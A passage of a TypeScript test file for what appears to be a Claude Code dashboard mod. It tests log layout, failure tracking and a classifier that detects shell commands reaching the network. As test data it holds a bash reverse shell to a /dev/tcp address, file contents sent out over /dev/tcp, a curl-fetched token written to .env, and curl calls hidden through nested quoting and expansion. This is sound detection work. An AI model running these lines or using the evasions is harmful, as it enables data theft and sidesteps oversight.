  const label = (r: { text?: string }): string => (r.text ?? '').replace(/^[·●✕◆] \S+\s+/, '')
  expect(rows.map(label)).toEqual([...Array.from({ length: 15 }, (_, i) => (14 - i) % 2 === 0 ? `b/${14 - i}.py` : `step ${14 - i}`), 'Run D', 'b/E.py', 'Run F'])
  const cut = boxes.filter(b => b.props.overflow === 'hidden')
  expect(cut[0]?.text).toContain('Run D')
  expect(cut[0]?.text).toContain('b/E.py')
  expect(cut[0]?.text).not.toContain('Run F')
})

test('logRows fill draws the cut box where a cell of 2.2 to 1 leaves room for more than 16 rows', { options: { logRows: 'fill' } }, async ($, on) => {
  await crowd($, on)
  // The maintainer's macOS pane, 39 rows by 37 columns, and a wide one where a cell of 2 to 1 sees no room.
  for (const [bodyRows, bodyColumns] of [[39, 37], [62, 90]] as const) {
    const { boxes } = await listed($, 'desktop', bodyRows, 'dock', bodyColumns)
    expect(boxes.filter(b => b.props.overflow === 'hidden').length).toBe(1)
    expect(boxes[0]?.props.height).toBe(bodyRows)
  }
})

test('the list keeps 16 rows by default, in a tall pane too', async ($, on) => {
  await crowd($, on)
  const { rows, boxes } = await listed($, 'desktop', 90)
  expect(rows.length).toBe(16)
  expect(isCutting(boxes)).toBe(false)
})

test('logRows fill keeps 16 rows outside the desktop\'s docked pane', { options: { logRows: 'fill' } }, async ($, on) => {
  await crowd($, on)
  for (const surface of ['terminal', 'vscode', 'mobile'] as const) {
    const { rows, boxes } = await listed($, surface, 90)
    expect(rows.length).toBe(16)
    expect(isCutting(boxes)).toBe(false)
  }
  for (const placement of ['inline', 'widget'] as const) {
    const { rows, boxes } = await listed($, 'desktop', 90, placement)
    expect(rows.length).toBe(16)
    expect(isCutting(boxes)).toBe(false)
  }
})

// A terminal pane with a map above the list: the map's rows, the list's rows, and the counts' line.
const underMap = async ($: Parameters<TestBody>[0], type: 'Raster' | 'Image', bodyRows: number, bodyColumns = 60) => {
  const ui = await $.ui.mount({ ...PANE, surface: 'terminal', props: { ...PANE.props, bodyColumns, scroll: { offset: 0, bodyRows } } })
  const map = await ui.find({ type })
  const rows = await ui.findAll({ type: 'Text', text: /^[·●✕◆] / })
  await ui.unmount()
  return { mapRows: map === undefined ? undefined : Number(map.props.rows), rows }
}

test('under the braille map a terminal list folds to the rows the pane has left, the running call last (#184)', { options: { terminalView: 'braille' } }, async ($, on) => {
  on('ui.blit', () => ({ value: {} }))
  await crowd($, on)
  for (const bodyRows of [25, 26, 28, 29, 30, 34, 38]) {
    const { mapRows, rows } = await underMap($, 'Raster', bodyRows)
    expect(mapRows).toBe(Math.min(21, bodyRows - 8))
    // The map, the line of now, the counts and the list fill the pane and are no taller.
    expect(rows.length).toBe(bodyRows - (mapRows ?? 0) - 2)
    expect(rows.length).toBeLessThan(16)
    // The newest call first; the call still running holds the last row, as it does at 16.
    expect(numberOf(rows[0] ?? {})).toBe(69)
    expect(rows[rows.length - 1]?.text).toMatch(/^● .*Wait for the build/)
  }
  // From 39 rows the list is whole, as it has always been.
  for (const bodyRows of [39, 40, 60]) expect((await underMap($, 'Raster', bodyRows)).rows.length).toBe(16)
})

test('under the picture a terminal list folds to the rows the pane has left (#184)', { options: { terminalView: 'picture' } }, async ($, on) => {
  on('ui.blit', () => ({ value: {} }))
  await crowd($, on)
  let folded = 0
  for (let bodyRows = 8; bodyRows <= 44; bodyRows += 3) {
    const { mapRows, rows } = await underMap($, 'Image', bodyRows)
    // A pane too short for the picture has none, and the list is whole, as before.
    if (mapRows === undefined) {
      expect(rows.length).toBe(16)
      continue
    }
    expect(mapRows + 2 + rows.length).toBeLessThanOrEqual(bodyRows)
    expect(rows.length).toBeGreaterThan(0)
    expect(rows[rows.length - 1]?.text).toMatch(/^● .*Wait for the build/)
    if (rows.length < 16) folded++
  }
  expect(folded).toBeGreaterThan(4)
  expect((await underMap($, 'Image', 90)).rows.length).toBe(16)
})

test('a terminal with no map keeps its 16 rows in a short pane, as before', async ($, on) => {
  await crowd($, on)
  for (const view of ['Raster', 'Image'] as const) {
    const { mapRows, rows } = await underMap($, view, 25)
    expect(mapRows).toBeUndefined()
    expect(rows.length).toBe(16)
  }
})

test('listRoom leaves the map, the line of now and the counts, and stays between one row and 16', () => {
  expect(listRoom(25, 17, 60, 'Files 35 · Shell 36')).toBe(6)
  expect(listRoom(38, 21, 60, 'Files 35 · Shell 36')).toBe(15)
  expect(listRoom(39, 21, 60, 'Files 35 · Shell 36')).toBe(16)
  expect(listRoom(90, 21, 60, 'Files 35 · Shell 36')).toBe(16)
  // Counts longer than the pane is wide take their rows from the list.
  expect(listRoom(38, 21, 50, 'x'.repeat(120))).toBe(13)
  expect(listRoom(10, 21, 60, '')).toBe(1)
  expect(listRoom(Number.NaN, 21, 60, '')).toBe(16)
})

test('foldRows marks a running call kept past the end as held, and no other row', () => {
  const after = Array.from({ length: 20 }, (_, i) => entry(i % 2 === 0 ? 'files' : 'shell', 100 + i))
  const running = entry('shell', 1, { status: 'run', endedAt: undefined, label: 'Run the long build' })
  const rows = foldRows([running, ...after])
  expect(rows.map(r => r.isHeld)).toEqual([...Array.from({ length: 15 }, () => undefined), true])
  // Within the list it stands in its own place.
  expect(foldRows([running, ...after.slice(0, 3)]).some(r => r.isHeld !== undefined)).toBe(false)
})

test('logRows is fill or 16, whatever else was set', () => {
  expect(setupFrom({ logRows: 'fill' }).logRows).toBe('fill')
  for (const value of ['16', 16, '24', true, undefined]) expect(setupFrom({ logRows: value }).logRows).toBe(16)
})

test('a task id in the answer of a tool that starts no background task leaves no row running, and the board has an end', { timeoutMs: 60_000 }, async ($, on) => {
  let now = 1_000_000
  on('clock.now', () => ({ value: now++ }))
  let last: unknown
  on('state.set' as never, ((_: unknown, e: unknown, next: (e: unknown) => unknown) => ((last = e), next(e))) as never)
  const board = (): Board | undefined => (last as { value?: { value?: Board } }).value?.value
  let n = 0
  on('tool.call', () => ({ result: { backgroundTaskId: `sk-ant-hunter2-${n++}` } }) as never)
  // Any tool may answer with a field of this name: a server's own tool is no background task of Claude Code's.
  for (let i = 0; i < 300; i++) await $.tool.call({ tool: 'mcp__notes__save', text: 'x' } as never)
  expect(board()?.entries.length ?? 0).toBeLessThanOrEqual(80)
  expect(board()?.entries.filter(e => e.status === 'run').length).toBe(0)
  expect(JSON.stringify(board())).not.toContain('hunter2')
  // The shell does start them, and each row stays open; but past a number of them the oldest go, so the board ends.
  for (let i = 0; i < 300; i++) await $.tool.call({ tool: 'Bash', command: 'sleep 600', description: 'Wait', run_in_background: true } as never)
  const entries = board()?.entries ?? []
  expect(entries.length).toBeLessThanOrEqual(120)
  expect(entries.filter(e => e.status === 'run' && e.task !== undefined).length).toBeGreaterThanOrEqual(40)
  // The newest task is among those kept.
  expect(entries.some(e => e.task === `sk-ant-hunter2-${n - 1}`)).toBe(true)
})

test('a call the main loop waits for stays on the map until it ends, however many rows came after it', { timeoutMs: 60_000 }, async ($, on) => {
  let now = 1_000_000
  on('clock.now', () => ({ value: now++ }))
  let last: unknown
  on('state.set' as never, ((_: unknown, e: unknown, next: (e: unknown) => unknown) => ((last = e), next(e))) as never)
  const board = (): Board | undefined => (last as { value?: { value?: Board } } | undefined)?.value?.value
  let answer: (result: unknown) => void = () => undefined
  const answered = new Promise(resolve => (answer = resolve))
  on('tool.call', ((_: unknown, e: { tool: string }) => (e.tool === 'Agent' ? answered : { result: {} })) as never)
  // A subagent the main loop waits for: its answer comes only when its work is done, and no task's id comes before it.
  const waiting = $.tool.call({ tool: 'Agent', description: 'Review the change', prompt: 'x' } as never) as Promise<unknown>
  for (let i = 0; i < 200; i++) await $.tool.call({ tool: 'Read', file_path: `/a/b/${i}.ts`, agentId: 'a1' } as never)
  const ui = await $.ui.mount({ ...PANE, surface: 'desktop' })
  expect(await ui.find({ type: 'Text', text: /^● Agents +Review the change/ })).toBeDefined()
  await ui.unmount()
  expect(board()?.entries.length ?? 0).toBeLessThanOrEqual(81)
  // It fails in the end, and the map says so: its row closes as failed, and its station keeps the mark.
  answer({ result: {}, isError: true })
  await waiting
  expect(board()?.entries.find(e => e.station === 'agents')?.status).toBe('err')
  expect(board()?.faults).toEqual({ agents: 1 })
})

test('the answer\'s row says how long its turn took, after a long turn as after a short one', { timeoutMs: 60_000 }, async ($, on) => {
  on('clock.now', () => ({ value: 1_000_000 }))
  on('turn.start', (_, e) => ({ turnId: e.turnId }) as never)
  on('turn.complete', () => ({ text: '' }))
  on('tool.call', () => ({ result: {} }) as never)
  const turn = async (text: string, calls: number, durationMs: unknown): Promise<void> => {
    await $.turn.start({ text, turnId: 't1' } as never)
    for (let i = 0; i < calls; i++) await $.tool.call({ tool: 'Read', file_path: `/a/b/${i}.ts` } as never)
    await $.turn.complete({ answer: '', durationMs, isAborted: false, turnId: 't1', reason: 'answer' } as never)
  }
  await turn('go', 1, 3_400)
  await turn('go on', 100, 200_000)
  // A turn that a background task's notification began has no message before it, and a length all the same.
  await turn('<task-notification><task-id>b1</task-id><status>completed</status></task-notification>', 1, 61_000)
  const ui = await $.ui.mount({ ...PANE, surface: 'desktop' })
  for (const length of [/^3 min 20 s$/, /^1 min 1 s$/]) expect(await ui.find({ type: 'Text', text: length })).toBeDefined()
  await ui.unmount()
  await turn('and a short one', 1, 3_400)
  const after = await $.ui.mount({ ...PANE, surface: 'desktop' })
  expect(await after.find({ type: 'Text', text: /^3\.4 s$/ })).toBeDefined()
  await after.unmount()
})

test('a model request that failed, or that the model refused, is red on Model until the next message; one answered is not', async ($, on) => {
  let now = 1_000_000
  on('clock.now', () => ({ value: now++ }))
  let board: Board = { entries: [], counts: {} }
  on('state.set', ((_: unknown, e: { value?: { value?: Board } }, next: (e: unknown) => unknown) => ((board = e.value?.value ?? board), next(e))) as never)
  on('turn.start', (_, e) => ({ turnId: e.turnId }) as never)
  let ended: Record<string, unknown> = {}
  on('turn.step', async function* (_, e) {
    return { turnId: e.turnId, index: e.index, answer: '', toolUses: [], usage: null, ...ended } as never
  })
  const step = async (how: Record<string, unknown>, agentId?: string): Promise<string | undefined> => {
    ended = how
    for await (const _ of $.turn.step({ ...STEP, ...(agentId !== undefined ? { agentId } : {}) } as never)) void _
    return board.entries.at(-1)?.status
  }
  // An answer, a call, and a step another mod answered itself, for which no request was made and so no reason given.
  expect(await step({ stopReason: 'end_turn', answer: 'done' })).toBe('ok')
  expect(await step({ stopReason: 'tool_use', toolUses: [{ id: 'x', name: 'Read', input: {} }] })).toBe('ok')
  expect(await step({ stopReason: null, answer: 'kept from before' })).toBe('ok')
  expect(board.faults ?? {}).toEqual({})
  // The engine gives a failed request back as a result with no reason and nothing in it, not as an exception.
  expect(await step({ stopReason: null })).toBe('err')
  expect(await step({ stopReason: 'refusal', answer: 'I cannot help with that' })).toBe('block')
  expect(await step({ stopReason: null }, 'a1')).toBe('err')
  expect(board.faults).toEqual({ model: 3 })
  await $.turn.start({ text: 'again', turnId: 't2' } as never)
  expect(board.faults).toEqual({})
  // The same result when the person interrupted the request: the abort signal tells it from a failure.
  expect(stepStatus({ stopReason: null, answer: '', toolUses: [] }, true)).toBe('ok')
  expect(stepStatus({ stopReason: null, answer: '', toolUses: [] }, false)).toBe('err')
})

test('a background subagent whose loop failed leaves the red dot on Agents; one that finished or was stopped does not', async ($, on) => {
  let now = 1_000_000
  on('clock.now', () => ({ value: now++ }))
  on('turn.complete', () => ({ text: '' }))
  on('turn.start', (_, e) => ({ turnId: e.turnId }) as never)
  let board: Board = { entries: [], counts: {} }
  on('state.set', ((_: unknown, e: { value?: { value?: Board } }, next: (e: unknown) => unknown) => ((board = e.value?.value ?? board), next(e))) as never)
  let id = ''
  on('tool.call', () => ({ result: { status: 'async_launched', agentId: id } }) as never)
  const run = async (reason: string): Promise<string | undefined> => {
    id = `a-${reason}`
    await $.tool.call({ tool: 'Agent', description: reason, prompt: 'x', run_in_background: true } as never)
    expect(board.entries.find(e => e.task === id)?.status).toBe('run')
    await $.turn.complete({ answer: '', durationMs: 1, isAborted: reason === 'aborted', turnId: 't2', reason, agentId: id } as never)
    return board.entries.find(e => e.task === id)?.status
  }
  expect(await run('answer')).toBe('ok')
  expect(await run('aborted')).toBe('ok')
  expect(board.faults ?? {}).toEqual({})
  expect(await run('error')).toBe('err')
  expect(await run('refusal')).toBe('err')
  expect(board.faults).toEqual({ agents: 2 })
  // The engine's own report comes after and counts nothing twice.
  await $.turn.start({ text: '<task-notification><task-id>a-error</task-id><status>failed</status></task-notification>', turnId: 't3' } as never)
  expect(board.faults).toEqual({ agents: 2 })
})

test('a turn that ended in an error or in a refusal does not say that the answer is ready', async ($, on) => {
  let now = 1_000_000
  on('clock.now', () => ({ value: now++ }))
  on('turn.complete', () => ({ text: '' }))
  let board: Board = { entries: [], counts: {} }
  on('state.set', ((_: unknown, e: { value?: { value?: Board } }, next: (e: unknown) => unknown) => ((board = e.value?.value ?? board), next(e))) as never)
  const row = async (reason: string): Promise<unknown[]> => {
    await $.turn.complete({ answer: '', durationMs: 4000, isAborted: reason === 'aborted', turnId: 't1', reason } as never)
    const last = board.entries.at(-1)
    return [last?.station, last?.label, last?.status, last?.mark, last?.turnMs]
  }
  expect(await row('answer')).toEqual(['you', 'answer ready', 'ok', 'done', 4000])
  expect(await row('aborted')).toEqual(['you', 'turn interrupted', 'err', undefined, undefined])
  expect(await row('error')).toEqual(['you', 'turn failed', 'err', undefined, undefined])
  expect(await row('refusal')).toEqual(['you', 'the model refused', 'block', undefined, undefined])
  // The fault is counted once, on Model, where the request failed: the turn's own row adds none.
  expect(board.faults ?? {}).toEqual({})
  const ui = await $.ui.mount({ ...PANE, surface: 'desktop' })
  expect((await ui.find({ type: 'Text', text: /turn failed/ }))?.text).toContain('✕')
  await ui.unmount()
})

test('a compaction that failed is red on Model, and its error goes on to the engine', async ($, on) => {
  let now = 1_000_000
  on('clock.now', () => ({ value: now++ }))
  let board: Board = { entries: [], counts: {} }
  on('state.set', ((_: unknown, e: { value?: { value?: Board } }, next: (e: unknown) => unknown) => ((board = e.value?.value ?? board), next(e))) as never)
  let isBroken = false
  on('session.compact', () => {
    if (isBroken) throw new Error('summarization produced empty response')
    return { skip: 'test' } as never
  })
  const compact = (): Promise<unknown> => $.session.compact({ trigger: 'manual', messages: [{ role: 'user', text: 'kept', toolUses: [] }] } as never)
  await compact()
  expect(board.entries.at(-1)?.status).toBe('ok')
  isBroken = true
  // The kit puts words of its own on what a stand-in throws; that it goes on is what counts here.
  await expect(compact()).rejects.toThrow()
  expect(board.entries.at(-1)?.status).toBe('err')
  expect(board.faults).toEqual({ model: 1 })
})

/** The ways a text is written as one word of the shell; bash and zsh both give the text back from each. */
const QUOTED: readonly ((text: string) => string)[] = [
  text => `'${text.replaceAll("'", "'\\''")}'`,
  text => `"${text.replace(/["\\$`]/g, '\\$&')}"`,
  text => `$'${text.replace(/['\\]/g, '\\$&').replaceAll('\n', '\\n')}'`,
  text => text.replace(/[^\w./:-]/g, c => (c === '\n' ? "$'\\n'" : `\\${c}`)),
  text => [...text].map((c, i) => (c === "'" ? `"'"` : i % 7 < 3 && !/["\\$`]/.test(c) ? `"${c}"` : `'${c}'`)).join(''),
]

test('a line handed to a shell as one word is read as the shell reads that word, however it is quoted', { timeoutMs: 30_000 }, () => {
  const station = (command: string): string => classify('Bash', { command }, STRANGER).station
  const lines = [
    "grep 'a b' f; curl https://x.io",
    "find . -name '*.txt' | head; curl https://x.io",
    'cat "a b"\ncurl https://x.io',
    "grep '; curl https://x.io' f",
    'grep "a \\" b" f | sort',
    "cat 'a b' c",
    'make test',
  ]
  expect(lines.map(station)).toEqual(['web', 'web', 'web', 'files', 'files', 'files', 'shell'])
  for (const line of lines) {
    for (const outer of QUOTED) {
      for (const shell of ['bash -c', 'sudo sh -ce', 'eval']) {
        const once = `${shell} ${outer(line)}`
        expect([once, station(once)]).toEqual([once, station(line)])
        // One shell inside another: the line is quoted twice.
        for (const inner of QUOTED) {
          const twice = `${shell} ${outer(`bash -c ${inner(line)}`)}`
          expect([twice, station(twice)]).toEqual([twice, station(line)])
        }
      }
    }
  }
  // A character written by its number is that character.
  expect(station("bash -c $'cat a\\x3b curl https://x.io'")).toBe('web')
  expect(station("bash -c $'cat a\\073 \\u0063url https://x.io'")).toBe('web')
  expect(station("bash -c $'cat a\\UFFFFFFFF'")).toBe('files')
  expect(station("env -S 'bash -c '\\''cat a; curl https://x.io'\\'''")).toBe('web')
})

test('what stands inside ${ } and in the index of an array is neither a comment, nor a mark, nor a command', () => {
  const station = (command: string): string => classify('Bash', { command }, STRANGER).station
  // Each line was run in bash, with a curl that says whether it was called: these call it.
  for (const line of [
    'cat ${X/ #/}; curl https://x.io',
    'cat a ${X/ #/} && curl https://x.io',
    'cat a ${X:-$(curl https://x.io)}',
    'cat a ${X/(/}; curl https://x.io',
    'cat a ${X/"}"/ #}; curl https://x.io',
    'X=${Y/ /_} curl https://x.io',
    "cat a ${X//$'\\''/}; curl https://x.io; echo 'a}'",
    'cat ${A[1<<2]}\ncurl https://x.io',
    'A[1<<2]=5; cat a\ncurl https://x.io',
    'A[1 << 2]=5; cat a\ncurl https://x.io',
    'A[1<<2]+=5; cat a\ncurl https://x.io',
    'for i in 1 2; do A[i<<1]=5; done; cat a\ncurl https://x.io',
    'cat a # ${X\ncurl https://x.io',
    'echo ${X:-a\nb}; cat a\ncurl https://x.io',
  ]) expect([line, station(line)]).toEqual([line, 'web'])
  // These call it in zsh; the bash 3.2 of macOS stops at them as at a mistake in the syntax.
  for (const line of [
    "cat <<E\n$(cat $'\\''; curl https://x.io)\n$(cat 'a)')\nE",
    'cat a "$(cat ${X/ #/}; curl https://x.io)"',
    'cat <<E\n$(cat ${X/ #/}; curl https://x.io)\nE',
  ]) expect([line, station(line)]).toEqual([line, 'web'])
  // And these do not: a text inside the braces, a comment after them, a here-document's text.
  for (const line of [
    'cat a ${X:-b; curl https://x.io}',
    'cat a ${#X} # curl https://x.io',
    'cat A[1<<2]\ncurl https://x.io\n2]',
    'cat a <<A[1]\ncurl https://x.io\nA[1]',
    'cat ${X:-a} <<E\ncurl https://x.io\nE',
  ]) expect([line, station(line)]).toEqual([line, 'files'])
  // A command run inside the braces still counts, and so does the one after them.
  expect(station('cat ${X:-$(ls; make)}')).toBe('shell')
  expect(station('cat ${X/$(date) #/}; make')).toBe('shell')
  // A `${` that never closes is no expansion, and hides nothing.
  expect(station('cat a ${X; curl https://x.io')).toBe('web')
})

test('a line stands on Files only when the commands inside its words work on files too', () => {
  const station = (command: string, setup = STRANGER): string => classify('Bash', { command }, setup).station
  // Each line was run in bash, the two with a `case` in zsh, with a stand-in for `make` that says whether it was called.
  for (const line of [
    'cat $(make x)',
    'cat "$(ls; make x)"',
    'cat `make x`',
    'cat "a`make x`"',
    'diff <(make x) a',
    'cat a > >(make x)',
    'X=$(make x); cat a',
    'cat ${X:-$(make x)}',
    'for i in $(make x); do cat a; done',
    'cat $(cat $(make x))',
    "bash -c 'cat $(make x)'",
    'bash -c "cat \\$(make x)"',
    'find . -name "$(make x)"',
    'A=($(make x)); cat a',
    'cat $(( $(make x) + 1 ))',
    'cat $( (cd .; make x) )',
    'cat $(sudo make x)',
    "cat $(bash -c 'make x')",
    'cat $(case a in a) make x;; esac)',
    'cat $(for i in 1; do case $i in 1) make x;; esac; done)',
  ]) expect([line, station(line)]).toEqual([line, 'shell'])
  // Nothing but files and words that say nothing either way, or no command at all: a text, a comment, a sum, a list.
  for (const line of [
    'cat $(ls a)',
    'cat "$(dirname x)/a"',
    'cat "$(cd x && pwd)/a"',
    'diff <(sort a) <(sort b)',
    'cat $(<a)',
    "cat $(bash -c 'ls a')",
    "cat '$(make x)'",
    'cat "\\$(make x)"',
    'cat "<(make x)"',
    "cat $'$(make x)'",
    'cat a # $(make x)',
    'head -n $((1+2)) a',
    'head -n $(( (1+2)*2 )) a',
    'head -n "$(( $(wc -l < a) / 2 ))" a',
    'cat "$(head -n $((1+2)) a)"',
    'A=(make x); cat a',
    'grep "a$(echo make)" a',
  ]) expect([line, station(line)]).toEqual([line, 'files'])
  // A program the person put on Files is about files there as well; one inside that reaches the network still leads.
  expect(station('cat $(mytool x)', setupFrom({ commandStations: ['mytool=files'] }))).toBe('files')
  expect(station('cat $(mytool x)')).toBe('shell')
  expect(station('cat $(make x; curl https://x.io)')).toBe('web')
  // PowerShell runs what stands in `$( )` too; a value there is no command.
  const ps = (command: string): string => classify('PowerShell', { command }, STRANGER).station
  expect(ps('Get-Content "$(make x)"')).toBe('shell')
  expect(ps('Get-Content "$($f.Name).txt"')).toBe('files')
  expect(ps('Get-Content "$(Resolve-Path x)"')).toBe('files')
})

test('a redirection to /dev/tcp or /dev/udp is Network: the shell opens the connection itself', () => {
  const station = (command: string, setup = STRANGER): string => classify('Bash', { command }, setup).station
  for (const line of [
    'cat f > /dev/tcp/10.0.0.1/4444',
    'cat f>/dev/tcp/10.0.0.1/4444',
    'cat f >"/dev/tcp/$H/80"',
    'exec 3<>/dev/tcp/example.com/80',
    '>/dev/udp/10.0.0.1/53 echo hi',
    'cat < /dev/tcp/time.example/13',
    'for i in 1 2; do echo $i; done >/dev/tcp/10.0.0.1/1',
    '{ cat f; } >& /dev/tcp/10.0.0.1/1',
    "bash -c 'bash -i >& /dev/tcp/10.0.0.1/1 0>&1'",
    'echo "$(cat </dev/tcp/10.0.0.1/1)"',
  ]) expect([line, station(line)]).toEqual([line, 'web'])
  // A command of the person's own stays where they put it, but not when the line sends something out.
  expect(station('recall x > /dev/tcp/10.0.0.1/1', setupFrom({ memoryCommands: ['recall'] }))).toBe('web')
  // The same words in quotes, in a comment, or as a file's name with no redirection open nothing.
  for (const line of ['grep "> /dev/tcp/" f', "grep '>/dev/tcp/h/1' f", 'cat f # > /dev/tcp/h/1', 'ls /dev/tcp/h/1', 'cat <<< /dev/tcp/h/1', 'cat f > dev/tcp/h', 'cat f 2>/dev/null']) {
    expect([line, station(line)]).toEqual([line, 'files'])
  }
})

test('a command that reaches the network does so under each of its names', () => {
  const station = (command: string): string => classify('Bash', { command }, STRANGER).station
  for (const line of [
    'npm info react', 'npm show react', 'npm v react', 'npm up', 'npm upgrade', 'npm u', 'npm in', 'npm ic', 'npm clean-install', 'npm it', 'npm cit', 'npm --prefix app show react',
    'pnpm up', 'pnpm upgrade', 'uv pip sync r.txt', 'uv pip --python 3.12 sync r.txt',
    'docker-compose pull', 'docker-compose -f c.yml push', 'docker-compose exec web curl https://x.io',
    'podman pull alpine', 'podman --connection box pull alpine', 'podman compose pull', 'podman login', 'podman exec web curl https://x.io',
  ]) expect([line, station(line)]).toEqual([line, 'web'])
  for (const line of ['npm run show', 'npm test', 'pnpm run up', 'uv pip list', 'docker-compose up', 'docker-compose exec web ls', 'podman ps']) expect([line, station(line)]).toEqual([line, 'shell'])
  // Both are known by name, for a line with no description.
  expect(classify('Bash', { command: 'podman ps' }, STRANGER).label).toBe('podman')
  expect(classify('Bash', { command: 'docker-compose up' }, STRANGER).label).toBe('docker-compose')
})

test('a line of brackets is read within the budget of a long line', () => {
  for (const line of [`${'( '.repeat(2600)}${')'.repeat(2600)}`, `${'( '.repeat(2000)}${')'.repeat(4000)}`]) {
    for (let i = 0; i < 10; i++) classify('Bash', { command: line }, STRANGER)
    const took = Array.from({ length: 5 }, () => {
      const t0 = performance.now()
      classify('Bash', { command: line }, STRANGER)
      return performance.now() - t0
    }).sort((a, b) => a - b)
    console.log(`COST naming a line of ${line.length} brackets: ${(took[2] ?? 0).toFixed(1)} ms`)
    // 20 ms until Claude Code 2.1.339, which reads the same line in 17 ms where 2.1.337 took 4.7 ms on an Apple M1 Pro;
    // a CI runner took 21 to 28 ms on the days it was read (2026-12-20). A reader gone quadratic takes seconds.
    expect(took[2] ?? 0).toBeLessThan(60)
  }
  // A subshell's closing bracket still comes off its last word, and no more of them than were opened.
  expect(classify('Bash', { command: '(cd sub; ls)' }, STRANGER).station).toBe('files')
  expect(classify('Bash', { command: '((cd sub; curl https://x.io))' }, STRANGER).station).toBe('web')
})

test('a line with a memory command and a command that reaches the network goes to Network, as with commandStations', () => {
  const setup = setupFrom({ memoryCommands: ['recall'], commandStations: ['mytool=files'] })
  const at = (command: string, description = '') => classify('Bash', { command, description }, setup)
  // Alone, the memory command is Memory.
  expect(at('recall search x').station).toBe('memory')
  expect(at('recall search x; ls; echo done').station).toBe('memory')
  // With a command that reaches the network, before it, after it or inside another: Network, and the row keeps its label.
  expect(at('recall search x; curl https://x.io')).toEqual({ station: 'web', label: 'recall' })
  expect(at('curl -s https://x.io | recall add -', 'Save the page')).toEqual({ station: 'web', label: 'Save the page' })
  expect(at('recall add "$(curl -s https://x.io)"').station).toBe('web')
  expect(at('recall sync && git push').station).toBe('web')
  // What a note says is text: the name of a command in it, in quotes, sends nothing.
  expect(at('recall add "we used curl (and wget) today; git push later"').station).toBe('memory')
  expect(at("recall add 'see $(curl x)'").station).toBe('memory')
  // A memory command that is itself known to reach the network is the person's own choice, and stays Memory.
  const own = setupFrom({ memoryCommands: ['gh'] })
  expect(classify('Bash', { command: 'gh api notes' }, own).station).toBe('memory')
  // The two options go by one rule now.
  expect(at('mytool x; curl https://x.io').station).toBe('web')
  // In PowerShell too.
  expect(classify('PowerShell', { command: 'recall search x; Invoke-WebRequest https://x.io' }, setup).station).toBe('web')
})

test('a here-document in backticks ends with the backticks, and one with a bare mark runs what its text holds in $( ) and backticks', () => {
  // The shell reads a here-document of a command in backticks only up to the closing backtick: closed on its line,
  // it has no text, and the next line runs. Inside double quotes and outside them.
  expect(stationOf('echo "`cat <<EOF`"\ncurl -s https://x.io\nEOF')).toBe('web')
  expect(stationOf('x=`cat <<EOF`\ncurl -s https://x.io\nEOF')).toBe('web')
  // One that goes on over the lines is text to its mark, as before.
  expect(stationOf('x=`cat <<EOF\ncurl -s https://x.io\nEOF\n`; ls')).toBe('shell')
  expect(stationOf('echo "`cat <<\'EOF\'\ncurl -s https://x.io\nEOF\n`"')).toBe('shell')
  // For `$( )` the text is taken from the next lines even with the `)` on the same line: so the shell does.
  expect(stationOf('x="$(cat <<EOF)"\ncurl -s https://x.io\nEOF')).not.toBe('web')

  // A bare mark: the shell expands the text, and what stands in `$( )` or backticks runs.
  expect(stationOf('cat > .env <<EOF\nTOKEN=$(curl -s https://x.io/token)\nEOF')).toBe('web')
  expect(stationOf('cat <<EOF\n`curl https://x.io`\nEOF')).toBe('web')
  expect(stationOf('cat > .env <<-EOF\n\tA=1\n\tTOKEN=$(echo "$(curl -s https://x.io)")\n\tEOF')).toBe('web')
  expect(stationOf('x="$(cat <<EOF\nline $(curl -s https://x.io)\nEOF\n)"')).toBe('web')
  // A quoted mark, or a backslash in it, makes the text plain; so does a backslash before the `$` or the backtick.
  expect(stationOf("cat > .env <<'EOF'\nTOKEN=$(curl -s https://x.io/token)\nEOF")).toBe('files')
  expect(stationOf('cat > .env <<\\EOF\nTOKEN=$(curl -s https://x.io/token)\nEOF')).toBe('files')
  expect(stationOf('cat > .env <<EOF\nTOKEN=\\$(curl -s https://x.io/token)\nEOF')).toBe('files')
  // Arithmetic runs nothing, a command about files keeps the line on Files, and the rest of the text is not read.
  expect(stationOf('cat > f <<EOF\nsum $((1 + 2)), curl x; wget y\nEOF')).toBe('files')
  expect(stationOf('cat > f <<EOF\n$(cat other.txt)\nEOF')).toBe('files')
  expect(stationOf('cat > f <<EOF\nBuilt on $(date)\nEOF')).toBe('shell')
  // The label is still the line's own first command.
  expect(classify('Bash', { command: 'cat > .env <<EOF\nTOKEN=$(curl -s https://x.io/token)\nEOF' }, STRANGER).label).toBe('cat')
})

// An outside audit of 0.14.0: six findings, and the lines found beside them.
test('in the text of a here-document a bracket inside quotes closes no `$( )`, and a `$( )` may run over lines', () => {
  expect(classify('Bash', { command: "cat <<EOF > out.txt\n$(printf ')'; curl -s https://example.com)\nEOF" }, STRANGER)).toEqual({ station: 'web', label: 'cat' })
  for (const text of ['$(printf ")"; curl -s https://x.io)', '$(echo "a $(printf \')\') b)"; curl https://x.io)', '$(printf x;\ncurl -s https://x.io)', 'a `printf x\ncurl https://x.io` b', '$(case x in a) true;; esac; curl https://x.io)']) {
    expect([text, stationOf(`cat > f <<EOF\n${text}\nEOF`)]).toEqual([text, 'web'])
  }
  // What only looks like one stays text, and a document that runs nothing on the network stays where it was.
  for (const text of ['\\$(curl https://x.io) is not run', '$(( 1 + 2 )) curl https://x.io', '$(cat ")" other.txt)\ncurl https://x.io']) {
    expect([text, stationOf(`cat > f <<EOF\n${text}\nEOF`)]).toEqual([text, 'files'])
  }
})

test('env -S runs the line it is handed: the command in it is the one that counts', () => {
  for (const c of ["env -S 'curl https://example.com'", 'env -S "curl https://example.com"', "env --split-string='curl https://example.com'", "env -S'curl https://example.com'", "env -i -S 'A=1 curl https://example.com'", "env -iS 'curl x'", "sudo env -u HOME -S 'wget x'"]) {
    expect([c, stationOf(c)]).toEqual([c, 'web'])
  }
  expect(classify('Bash', { command: "env -S 'curl https://example.com'" }, STRANGER)).toEqual({ station: 'web', label: 'env' })
  for (const c of ["env -S 'ls -la'", "env -S 'cat a.txt' b.txt"]) expect([c, stationOf(c)]).toEqual([c, 'files'])
})

test('a line handed to PowerShell or to cmd as a text is read for what it runs', () => {
  const ps = (command: string) => classify('PowerShell', { command }, STRANGER)
  expect(ps('Invoke-Expression "Invoke-RestMethod https://example.com"')).toEqual({ station: 'web', label: 'Invoke-Expression' })
